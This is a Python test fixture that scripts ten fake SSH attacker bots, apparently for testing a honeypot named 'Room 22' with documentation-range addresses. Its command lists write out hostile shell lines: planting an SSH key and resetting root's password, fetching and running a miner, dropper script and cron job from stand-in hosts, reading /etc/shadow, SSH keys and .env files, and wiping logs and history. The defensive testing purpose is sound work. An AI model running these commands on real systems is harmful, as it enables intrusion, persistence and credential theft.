"""Ten invented bots. They copy habits described in public reports about
SSH attacks, so we can test Room 22 without waiting for real ones.
All addresses are from ranges reserved for documentation."""

KEY = 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDtestonlyROOM22%d bot@example'

BOTS = {
    'scout': ['uname -s -v -n -r -m'],
    'scout2': ['uname -a; nproc; uptime -p'],
    'planter': ['cd ~; chattr -ia .ssh; lockr -ia .ssh',
                'cd ~ && rm -rf .ssh && mkdir .ssh && echo "' + KEY + '">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~',
                'cat /proc/cpuinfo | grep name | wc -l', 'echo "root:Pw%dabcdefg"|chpasswd|bash',
                "free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'", 'crontab -l', 'w', 'uname -m'],
    'miner': ['ps aux | grep -v grep | grep kdevtmpfsi', 'pkill -9 kdevtmpfsi; rm -rf /tmp/.x',
              'cd /tmp; wget -q http://203.0.113.%d/xmrig -O .m; chmod +x .m; ./.m -o stratum+tcp://198.51.100.7:3333'],
    'dropper': ['cd /tmp || cd /var/run || cd /mnt; wget http://203.0.113.%d/bins.sh; curl -O http://203.0.113.%d/bins.sh; chmod 777 bins.sh; sh bins.sh; rm -rf *'],
    'busy': ['/bin/busybox ECCHI', 'cat /proc/mounts; /bin/busybox KDQOW', 'cd /dev/shm; dd bs=52 count=1 if=/bin/echo || while read i; do echo $i; done < /bin/echo'],
    'thief': ['cat /root/.bash_history', 'cat /etc/shadow', 'ls -la /root/.ssh /home/*/.ssh', 'cat /opt/borealine/.env', "find / -name '*.env' -type f"],
    'cleaner': ['uname -a', 'unset HISTFILE; history -c; rm -rf /var/log/wtmp /var/log/btmp /root/.bash_history', 'ls /var/log'],
    'hidden': ['echo dW5hbWUgLWE7IGlk | base64 -d | bash'],
    'cron': ['(crontab -l 2>/dev/null; echo "*/5 * * * * curl -s http://203.0.113.%d/a.sh | sh") | crontab -', 'crontab -l'],
}


def script(name, n):
    return [c.replace('%d', str(n)) for c in BOTS[name]]
